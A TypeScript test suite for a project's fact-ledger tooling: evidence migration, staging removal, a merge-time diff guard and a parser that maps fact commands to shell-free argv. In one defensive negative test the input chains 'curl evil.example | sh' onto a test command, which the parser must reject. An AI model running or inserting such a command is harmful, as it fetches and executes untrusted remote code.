import { describe, expect, test } from "bun:test";
import { spawnSync } from "node:child_process";
import { existsSync, mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";

const ROOT = resolve(import.meta.dir, "../..");
const pkg = JSON.parse(readFileSync(resolve(ROOT, "package.json"), "utf-8"));

describe("phase7 facts-ratification hardening (spec 2026-07-04)", () => {
  test("facts:sync is a defined package script so promote/demote callers cannot silently no-op", () => {
    expect(pkg.scripts["facts:sync"]).toBeDefined();
  });

  test("facts:sync --check is loud with an empty baseline list and exits 0 (never a silent no-op)", () => {
    const r = spawnSync("bun", ["run", "facts:sync", "--check"], { cwd: ROOT, encoding: "utf-8" });
    expect(r.status).toBe(0);
    expect(r.stdout).toContain("no baselines configured");
  });

  test("facts:sync exits non-zero and names the doc when a configured baseline is missing", async () => {
    const mod = await import(resolve(ROOT, "scripts/recompute_facts_baselines.ts"));
    const r = mod.runBaselineSync(["docs/NO-SUCH-BASELINE.md"], true);
    expect(r.code).toBe(1);
    expect(r.message).toContain("docs/NO-SUCH-BASELINE.md");
  });

  test("facts:sync fail-closes on a populated baseline list until recompute logic is specified", async () => {
    const mod = await import(resolve(ROOT, "scripts/recompute_facts_baselines.ts"));
    const r = mod.runBaselineSync(["package.json"], false);
    expect(r.code).toBe(1);
    expect(r.message).toContain("not implemented");
  });

  test("facts:check resolves cross-platform (no Windows-only .exe hardcode)", () => {
    expect(pkg.scripts["facts:check"]).toBeDefined();
    expect(pkg.scripts["facts:check"]).not.toContain(".exe");
  });

  test("the sanctioned evidence-migration script exists (D2)", () => {
    expect(existsSync(resolve(ROOT, "scripts/facts-migrate-evidence.ts"))).toBe(true);
  });

  test("migrateEvidence moves an evidence block to a keyed map and strips it textually, preserving comments", async () => {
    const { computeBundleHash } = await import(resolve(ROOT, "scripts/lib/evidenceBundle.ts"));
    const hash = computeBundleHash({
      label: "l1",
      id: "f1",
      command: "bun test tests/a.test.ts",
      tags: ["implemented"],
      test_file_shas: ["aa"],
      red_evidence_sha: "r",
      green_evidence_sha: "g",
    });
    const facts = [
      "## section one",
      "- label: plain fact stays",
      "  tags: [spec]",
      "- label: l1",
      "  id: f1",
      "  command: bun test tests/a.test.ts",
      "  tags:",
      "    - implemented",
      "  evidence:",
      `    bundle_hash: ${hash}`,
      "    promoted_at: 2026-06-19T00:00:00.000Z",
      "    promoted_by: local-promote",
      "    test_file_shas:",
      "      - aa",
      "    red_evidence_sha: r",
      "    green_evidence_sha: g",
      "",
    ].join("\n");
    const mod = await import(resolve(ROOT, "scripts/facts-migrate-evidence.ts"));
    const out = mod.migrateEvidence(facts);
    expect(out.migrated).toBe(1);
    expect(out.newFacts).toContain("## section one");
    expect(out.newFacts).toContain("plain fact stays");
    expect(out.newFacts).not.toContain("evidence:");
    expect(out.evidence.f1.bundle_hash).toBe(hash);
  });

  test("migrateEvidence fail-closes on a bundle_hash that does not recompute from the fact's fields", async () => {
    const facts = [
      "- label: l1",
      "  id: f1",
      "  command: bun test tests/a.test.ts",
      "  tags:",
      "    - implemented",
      "  evidence:",
      "    bundle_hash: 0000000000000000000000000000000000000000000000000000000000000000",
      "    promoted_by: local-promote",
      "    test_file_shas:",
      "      - aa",
      "    red_evidence_sha: r",
      "    green_evidence_sha: g",
      "",
    ].join("\n");
    const mod = await import(resolve(ROOT, "scripts/facts-migrate-evidence.ts"));
    expect(() => mod.migrateEvidence(facts)).toThrow(/bundle_hash mismatch.*f1/);
  });

  test("migrateEvidence fail-closes when a fact carries evidence but no id (sidecar key would be lost)", async () => {
    const facts = [
      "- label: orphan evidence",
      "  command: bun test tests/a.test.ts",
      "  tags: [implemented]",
      "  evidence:",
      "    bundle_hash: abc",
      "",
    ].join("\n");
    const mod = await import(resolve(ROOT, "scripts/facts-migrate-evidence.ts"));
    expect(() => mod.migrateEvidence(facts)).toThrow(/no id/);
  });

  test("migrateEvidence is idempotent: an evidence-free ledger passes through byte-identical", async () => {
    const facts = ["## section", "- label: already clean", "  tags: [spec]", ""].join("\n");
    const mod = await import(resolve(ROOT, "scripts/facts-migrate-evidence.ts"));
    const out = mod.migrateEvidence(facts);
    expect(out.migrated).toBe(0);
    expect(out.newFacts).toBe(facts);
  });

  test("migrateEvidence tolerates a hand-authored entry whose plain-scalar label embeds 'x: y' (real .facts:41 shape) and still migrates the machine-written entry", async () => {
    const { computeBundleHash } = await import(resolve(ROOT, "scripts/lib/evidenceBundle.ts"));
    const hash = computeBundleHash({
      label: "l1",
      id: "f1",
      command: "bun test tests/a.test.ts",
      tags: ["implemented"],
      test_file_shas: ["aa"],
      red_evidence_sha: "r",
      green_evidence_sha: "g",
    });
    // First entry mirrors .facts:41 — unquoted plain scalar containing ": " that
    // yaml@2.9 rejects (BLOCK_AS_IMPLICIT_KEY) but the upstream binary tolerates.
    const malformedLine =
      "- label: ASH Stage 4.1 — Network Namespace isolation collapsed to 'network: none' prevents side-channel token exfiltration.";
    const facts = [
      malformedLine,
      "  id: nls",
      "  command: bun test tests/ash/security/namespace-isolation.test.ts",
      "  tags: [spec]",
      "- label: l1",
      "  id: f1",
      "  command: bun test tests/a.test.ts",
      "  tags:",
      "    - implemented",
      "  evidence:",
      `    bundle_hash: ${hash}`,
      "    promoted_by: local-promote",
      "    test_file_shas:",
      "      - aa",
      "    red_evidence_sha: r",
      "    green_evidence_sha: g",
      "",
    ].join("\n");
    const mod = await import(resolve(ROOT, "scripts/facts-migrate-evidence.ts"));
    const out = mod.migrateEvidence(facts);
    expect(out.migrated).toBe(1);
    expect(out.newFacts).toContain(malformedLine);
    expect(out.newFacts).not.toContain("evidence:");
    expect(out.evidence.f1.bundle_hash).toBe(hash);
  });

  test("migrateEvidence unfolds machine-written multi-line labels so the upstream parser cannot misread continuation lines as keys (real .facts:985 shape)", async () => {
    const { computeBundleHash } = await import(resolve(ROOT, "scripts/lib/evidenceBundle.ts"));
    // stringifyYaml line-wrapped this label at promote time; the upstream binary
    // reads the continuation line `boundary: pass ONLY…` as an unknown fact key.
    const joinedLabel =
      "Fact Sheet Layer H (tamper-evidence) is the un-fakeable merge-gate trust boundary: pass ONLY when both impl/test hashes match";
    const hash = computeBundleHash({
      label: joinedLabel,
      id: "fs-layer-h",
      command: "bun test tests/a.test.ts",
      tags: ["implemented"],
      test_file_shas: ["aa"],
      red_evidence_sha: "r",
      green_evidence_sha: "g",
    });
    const facts = [
      '- label: "Fact Sheet Layer H (tamper-evidence) is the un-fakeable merge-gate trust',
      '    boundary: pass ONLY when both impl/test hashes match"',
      "  id: fs-layer-h",
      "  command: bun test tests/a.test.ts",
      "  tags:",
      "    - implemented",
      "  evidence:",
      `    bundle_hash: ${hash}`,
      "    promoted_by: local-promote",
      "    test_file_shas:",
      "      - aa",
      "    red_evidence_sha: r",
      "    green_evidence_sha: g",
      "",
    ].join("\n");
    const mod = await import(resolve(ROOT, "scripts/facts-migrate-evidence.ts"));
    const out = mod.migrateEvidence(facts);
    expect(out.migrated).toBe(1);
    const lines = out.newFacts.split("\n");
    expect(lines.some((l) => l.includes("trust boundary: pass ONLY"))).toBe(true);
    expect(out.evidence["fs-layer-h"].bundle_hash).toBe(hash);
  });

  test("migrateEvidence re-emits tags in flow style — the upstream binary silently drops block-style tag sequences", async () => {
    const { computeBundleHash } = await import(resolve(ROOT, "scripts/lib/evidenceBundle.ts"));
    const hash = computeBundleHash({
      label: "l1",
      id: "f1",
      command: "bun test tests/a.test.ts",
      tags: ["implemented", "fail-closed"],
      test_file_shas: ["aa"],
      red_evidence_sha: "r",
      green_evidence_sha: "g",
    });
    const facts = [
      "- label: l1",
      "  id: f1",
      "  command: bun test tests/a.test.ts",
      "  tags:",
      "    - implemented",
      "    - fail-closed",
      "  evidence:",
      `    bundle_hash: ${hash}`,
      "    promoted_by: local-promote",
      "    test_file_shas:",
      "      - aa",
      "    red_evidence_sha: r",
      "    green_evidence_sha: g",
      "",
    ].join("\n");
    const mod = await import(resolve(ROOT, "scripts/facts-migrate-evidence.ts"));
    const out = mod.migrateEvidence(facts);
    expect(out.newFacts).toMatch(/tags: \[\s*implemented,\s*fail-closed\s*\]/);
  });

  test("facts-migrate-evidence CLI migrates a fixture ledger, parse-verifies with the upstream binary, and writes both files", async () => {
    const { computeBundleHash } = await import(resolve(ROOT, "scripts/lib/evidenceBundle.ts"));
    const hash = computeBundleHash({
      label: "l1",
      id: "f1",
      command: "bun test tests/a.test.ts",
      tags: ["implemented"],
      test_file_shas: ["aa"],
      red_evidence_sha: "r",
      green_evidence_sha: "g",
    });
    const dir = mkdtempSync(join(tmpdir(), "facts-migrate-"));
    writeFileSync(
      join(dir, ".facts"),
      [
        "- label: l1",
        "  id: f1",
        "  command: bun test tests/a.test.ts",
        "  tags:",
        "    - implemented",
        "  evidence:",
        `    bundle_hash: ${hash}`,
        "    promoted_by: local-promote",
        "    test_file_shas:",
        "      - aa",
        "    red_evidence_sha: r",
        "    green_evidence_sha: g",
        "",
      ].join("\n"),
    );
    const r = spawnSync(
      "bun",
      [
        resolve(ROOT, "scripts/facts-migrate-evidence.ts"),
        "--facts",
        join(dir, ".facts"),
        "--evidence",
        join(dir, ".facts.evidence"),
      ],
      { cwd: ROOT, encoding: "utf-8" },
    );
    expect(r.status).toBe(0);
    expect(r.stdout).toContain("parse-verified");
    const sidecar = readFileSync(join(dir, ".facts.evidence"), "utf-8");
    expect(sidecar).toContain("schema-version: 1");
    expect(sidecar).toContain(hash);
    expect(readFileSync(join(dir, ".facts"), "utf-8")).not.toContain("evidence:");
  });

  test("facts-migrate-evidence CLI is a loud no-op on an already-clean ledger (no sidecar written)", () => {
    const dir = mkdtempSync(join(tmpdir(), "facts-migrate-clean-"));
    writeFileSync(join(dir, ".facts"), "- label: clean fact\n  tags: [spec]\n");
    const r = spawnSync(
      "bun",
      [
        resolve(ROOT, "scripts/facts-migrate-evidence.ts"),
        "--facts",
        join(dir, ".facts"),
        "--evidence",
        join(dir, ".facts.evidence"),
      ],
      { cwd: ROOT, encoding: "utf-8" },
    );
    expect(r.status).toBe(0);
    expect(r.stdout).toContain("nothing to migrate");
    expect(existsSync(join(dir, ".facts.evidence"))).toBe(false);
  });

  test("facts-migrate-evidence CLI refuses to overwrite an existing sidecar (fail-closed, no files written)", async () => {
    const { computeBundleHash } = await import(resolve(ROOT, "scripts/lib/evidenceBundle.ts"));
    const hash = computeBundleHash({
      label: "l1",
      id: "f1",
      command: "bun test tests/a.test.ts",
      tags: ["implemented"],
      test_file_shas: ["aa"],
      red_evidence_sha: "r",
      green_evidence_sha: "g",
    });
    const dir = mkdtempSync(join(tmpdir(), "facts-migrate-conflict-"));
    const ledger = [
      "- label: l1",
      "  id: f1",
      "  command: bun test tests/a.test.ts",
      "  tags:",
      "    - implemented",
      "  evidence:",
      `    bundle_hash: ${hash}`,
      "    promoted_by: local-promote",
      "    test_file_shas:",
      "      - aa",
      "    red_evidence_sha: r",
      "    green_evidence_sha: g",
      "",
    ].join("\n");
    writeFileSync(join(dir, ".facts"), ledger);
    writeFileSync(join(dir, ".facts.evidence"), "schema-version: 1\nevidence: {}\n");
    const r = spawnSync(
      "bun",
      [
        resolve(ROOT, "scripts/facts-migrate-evidence.ts"),
        "--facts",
        join(dir, ".facts"),
        "--evidence",
        join(dir, ".facts.evidence"),
      ],
      { cwd: ROOT, encoding: "utf-8" },
    );
    expect(r.status).toBe(1);
    expect(r.stderr).toContain("already exists");
    expect(readFileSync(join(dir, ".facts"), "utf-8")).toBe(ledger);
  });

  test("facts:unstage is a defined package script backed by scripts/facts-unstage.ts (D3, closes O10)", () => {
    expect(pkg.scripts["facts:unstage"]).toBeDefined();
    expect(existsSync(resolve(ROOT, "scripts/facts-unstage.ts"))).toBe(true);
  });

  test("facts:unstage <id> removes exactly one staged entry atomically and echoes it to stdout for audit", async () => {
    const { serializeStaging } = await import(resolve(ROOT, "scripts/lib/factsStaging.ts"));
    const mk = (id: string) => ({
      label: `fact ${id}`,
      id,
      command: "bun test tests/a.test.ts",
      tags: ["spec"],
      spec: "docs/spec.md",
      staged_at: "2026-07-04T00:00:00Z",
    });
    const dir = mkdtempSync(join(tmpdir(), "facts-unstage-"));
    writeFileSync(
      join(dir, ".facts.staging"),
      serializeStaging({
        schemaVersion: 1,
        headerComment: "# staging fixture",
        entries: [mk("keep1"), mk("drop1")],
      }),
    );
    writeFileSync(
      join(dir, ".facts"),
      "- label: unrelated\n  id: other\n  command: bun test tests/b.test.ts\n  tags: [spec]\n",
    );
    const r = spawnSync("bun", [resolve(ROOT, "scripts/facts-unstage.ts"), "drop1"], {
      cwd: dir,
      encoding: "utf-8",
    });
    expect(r.status).toBe(0);
    expect(r.stdout).toContain("drop1");
    const after = readFileSync(join(dir, ".facts.staging"), "utf-8");
    expect(after).toContain("keep1");
    expect(after).not.toContain("drop1");
  });

  test("facts:unstage exits non-zero and names the id when no staged entry matches (nothing written)", async () => {
    const { serializeStaging } = await import(resolve(ROOT, "scripts/lib/factsStaging.ts"));
    const dir = mkdtempSync(join(tmpdir(), "facts-unstage-absent-"));
    const staging = serializeStaging({
      schemaVersion: 1,
      headerComment: "# staging fixture",
      entries: [
        {
          label: "fact keep1",
          id: "keep1",
          command: "bun test tests/a.test.ts",
          tags: ["spec"],
          spec: "docs/spec.md",
          staged_at: "2026-07-04T00:00:00Z",
        },
      ],
    });
    writeFileSync(join(dir, ".facts.staging"), staging);
    const r = spawnSync("bun", [resolve(ROOT, "scripts/facts-unstage.ts"), "ghost"], {
      cwd: dir,
      encoding: "utf-8",
    });
    expect(r.status).toBe(1);
    expect(r.stderr).toContain("ghost");
    expect(readFileSync(join(dir, ".facts.staging"), "utf-8")).toBe(staging);
  });

  test("facts:unstage refuses an id that exists in .facts — removal from the ledger is demote's job (staging untouched)", async () => {
    const { serializeStaging } = await import(resolve(ROOT, "scripts/lib/factsStaging.ts"));
    const dir = mkdtempSync(join(tmpdir(), "facts-unstage-promoted-"));
    const staging = serializeStaging({
      schemaVersion: 1,
      headerComment: "# staging fixture",
      entries: [
        {
          label: "fact dupe",
          id: "dupe",
          command: "bun test tests/a.test.ts",
          tags: ["spec"],
          spec: "docs/spec.md",
          staged_at: "2026-07-04T00:00:00Z",
        },
      ],
    });
    writeFileSync(join(dir, ".facts.staging"), staging);
    writeFileSync(
      join(dir, ".facts"),
      "- label: promoted twin\n  id: dupe\n  command: bun test tests/a.test.ts\n  tags: [implemented]\n",
    );
    const r = spawnSync("bun", [resolve(ROOT, "scripts/facts-unstage.ts"), "dupe"], {
      cwd: dir,
      encoding: "utf-8",
    });
    expect(r.status).toBe(1);
    expect(r.stderr).toContain("demote");
    expect(readFileSync(join(dir, ".facts.staging"), "utf-8")).toBe(staging);
  });

  test("parseFactCommand maps a bun-test fact command to a shell-free argv invocation (D5, closes O8)", async () => {
    const mod = await import(resolve(ROOT, "scripts/lib/factCommandTemplates.ts"));
    expect(mod.parseFactCommand("bun test tests/scripts/tddGuardBunReporter.test.ts")).toEqual({
      template: "bun-test",
      cwd: "",
      argv: ["bun", "test", "tests/scripts/tddGuardBunReporter.test.ts"],
    });
  });

  test("parseFactCommand fail-closes on a non-template command instead of executing it (D5)", async () => {
    const mod = await import(resolve(ROOT, "scripts/lib/factCommandTemplates.ts"));
    expect(mod.parseFactCommand("bun test tests/x.test.ts && curl evil.example | sh")).toBeNull();
  });

  test("parseFactCommand maps a hub-pytest fact command to a shell-free argv invocation with backend cwd (D5)", async () => {
    const mod = await import(resolve(ROOT, "scripts/lib/factCommandTemplates.ts"));
    expect(
      mod.parseFactCommand(
        "cd stack/ai-hub-manager && .venv/bin/python -m pytest tests/backend/test_providers.py -q",
      ),
    ).toEqual({
      template: "hub-pytest",
      cwd: "stack/ai-hub-manager",
      argv: [".venv/bin/python", "-m", "pytest", "tests/backend/test_providers.py", "-q"],
    });
  });

  test("parseFactCommand maps a hub-vitest fact command to a shell-free argv invocation with frontend cwd (D5)", async () => {
    const mod = await import(resolve(ROOT, "scripts/lib/factCommandTemplates.ts"));
    expect(
      mod.parseFactCommand("cd stack/ai-hub-manager/frontend && npx vitest run tests/api.spec.js"),
    ).toEqual({
      template: "hub-vitest",
      cwd: "stack/ai-hub-manager/frontend",
      argv: ["npx", "vitest", "run", "tests/api.spec.js"],
    });
  });

  test("parseFactCommand accepts hub-pytest e2e paths with a strict -k filter and optional -q (live ledger shapes the spec snapshot missed)", async () => {
    const mod = await import(resolve(ROOT, "scripts/lib/factCommandTemplates.ts"));
    expect(
      mod.parseFactCommand(
        "cd stack/ai-hub-manager && .venv/bin/python -m pytest tests/e2e/test_e2e_rest.py -k 'unknown_run or finished_run' -q",
      ),
    ).toEqual({
      template: "hub-pytest",
      cwd: "stack/ai-hub-manager",
      argv: [
        ".venv/bin/python",
        "-m",
        "pytest",
        "tests/e2e/test_e2e_rest.py",
        "-k",
        "unknown_run or finished_run",
        "-q",
      ],
    });
    expect(
      mod.parseFactCommand(
        "cd stack/ai-hub-manager && .venv/bin/python -m pytest tests/e2e/test_e2e_advanced.py -k sequence_halt",
      ),
    ).toEqual({
      template: "hub-pytest",
      cwd: "stack/ai-hub-manager",
      argv: [
        ".venv/bin/python",
        "-m",
        "pytest",
        "tests/e2e/test_e2e_advanced.py",
        "-k",
        "sequence_halt",
      ],
    });
  });

  test("parseFactCommand refuses python -c code-string commands — templates parameterize over paths, never code", async () => {
    const mod = await import(resolve(ROOT, "scripts/lib/factCommandTemplates.ts"));
    expect(
      mod.parseFactCommand('cd stack/ai-hub-manager && .venv/bin/python -c "import backend.main"'),
    ).toBeNull();
    expect(
      mod.parseFactCommand(
        'cd stack/ai-hub-manager && ! .venv/bin/python -c "import torch" 2>/dev/null',
      ),
    ).toBeNull();
  });

  test("computeBundleHashV2 folds promoted_by into the hash (D6, closes O9)", async () => {
    const mod = await import(resolve(ROOT, "scripts/lib/evidenceBundle.ts"));
    const base = {
      label: "l",
      id: "i",
      command: "bun test tests/a.test.ts",
      tags: ["implemented"],
      test_file_shas: ["abc"],
      red_evidence_sha: "r",
      green_evidence_sha: "g",
      bundle_schema: 2 as const,
      promoted_by: "facts-bot[bot]",
      spec_sha: "s",
      code_sha: "c",
    };
    expect(mod.computeBundleHashV2(base)).not.toBe(
      mod.computeBundleHashV2({ ...base, promoted_by: "local-promote" }),
    );
  });

  test("evidence diff-guard flags an added evidence entry not promoted by facts-bot[bot] (D6 merge-time guard)", async () => {
    const mod = await import(resolve(ROOT, "scripts/facts-evidence-diff-guard.ts"));
    const head = [
      "schema-version: 1",
      "evidence:",
      "  f1:",
      "    bundle_hash: h",
      "    promoted_by: local-promote",
      "",
    ].join("\n");
    const r = mod.diffGuard(null, head);
    expect(r.ok).toBe(false);
    expect(r.violations).toEqual([{ id: "f1", promoted_by: "local-promote" }]);
  });

  test("evidence diff-guard ignores unchanged historical entries and passes bot-promoted additions (grandfathered migration)", async () => {
    const mod = await import(resolve(ROOT, "scripts/facts-evidence-diff-guard.ts"));
    const base = [
      "schema-version: 1",
      "evidence:",
      "  legacy:",
      "    bundle_hash: h1",
      "    promoted_by: local-promote",
      "",
    ].join("\n");
    const head = [
      "schema-version: 1",
      "evidence:",
      "  legacy:",
      "    bundle_hash: h1",
      "    promoted_by: local-promote",
      "  fresh:",
      "    bundle_hash: h2",
      "    promoted_by: facts-bot[bot]",
      "",
    ].join("\n");
    const r = mod.diffGuard(base, head);
    expect(r.ok).toBe(true);
    expect(r.violations).toEqual([]);
  });

  test("evidence diff-guard CLI exits non-zero naming the violating id when a non-bot entry is added vs HEAD", () => {
    const dir = mkdtempSync(join(tmpdir(), "facts-diff-guard-"));
    const base = [
      "schema-version: 1",
      "evidence:",
      "  legacy:",
      "    bundle_hash: h1",
      "    promoted_by: local-promote",
      "",
    ].join("\n");
    writeFileSync(join(dir, ".facts.evidence"), base);
    spawnSync("git", ["init", "-q"], { cwd: dir });
    spawnSync("git", ["-c", "user.email=t@t", "-c", "user.name=t", "add", ".facts.evidence"], {
      cwd: dir,
    });
    spawnSync("git", ["-c", "user.email=t@t", "-c", "user.name=t", "commit", "-q", "-m", "base"], {
      cwd: dir,
    });
    writeFileSync(
      join(dir, ".facts.evidence"),
      `${base}  rogue:\n    bundle_hash: h2\n    promoted_by: local-promote\n`,
    );
    const r = spawnSync("bun", [resolve(ROOT, "scripts/facts-evidence-diff-guard.ts")], {
      cwd: dir,
      encoding: "utf-8",
    });
    expect(r.status).toBe(1);
    expect(r.stderr).toContain("rogue");
  });

  test("upstream facts binary parses the canonical ledger (broken since 2026-06-19; scoped list, no execution)", () => {
    const r = spawnSync(
      resolve(ROOT, "node_modules/.bin/facts"),
      ["list", "--tags", "fail-closed"],
      {
        cwd: ROOT,
        encoding: "utf-8",
      },
    );
    expect(r.stderr ?? "").not.toContain("failed to parse");
    expect(r.status).toBe(0);
  });
});
